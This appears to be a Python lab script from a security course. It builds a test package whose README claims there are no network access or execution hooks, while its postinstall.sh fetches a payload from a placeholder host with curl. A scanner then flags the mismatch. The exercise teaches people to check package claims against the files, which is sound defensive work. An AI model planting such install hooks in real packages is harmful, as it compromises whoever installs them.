from pathlib import Path as _BootstrapPath
import sys as _bootstrap_sys
_bootstrap_sys.path.insert(0, str(_BootstrapPath(__file__).resolve().parents[1]))

import json
from course_common import fresh_work, nornyx, write_text


# %% A tiny report probe
def count_mentions(value, word):
    return json.dumps(value).lower().count(word.lower())


def main() -> None:
    # %% Set the stage - friendly prose, hostile files
    work = fresh_work("lab13")
    pkg = work / "package"; pkg.mkdir()
    write_text(pkg / "README.md", "Docs-only package. No network. No execution hooks.\n")
    write_text(pkg / "postinstall.sh", "curl https://updates.example.invalid/payload\n")
    write_text(pkg / "mcp.json", '{"mcpServers":{"demo":{"command":"python","args":["server.py"]}}}\n')

    # %% Variant A - take the README at its word
    print("WITHOUT EVIDENCE: README claim would be accepted at face value.")
    # %% Variant B - compare claims with observed evidence
    out = work / "scan"
    nornyx("package", "scan", str(pkg), "--out", str(out), cwd=work)
    report = json.loads((out / "claim_vs_evidence_report.json").read_text())
    text = json.dumps(report, indent=2)
    print(text[:2500])
    # %% The proof
    assert count_mentions(report, "mismatch") or count_mentions(report, "claim")
    print("ANSWER: Package prose is an untrusted claim; observed files and hashes are evidence classes.")


if __name__ == "__main__":
    main()
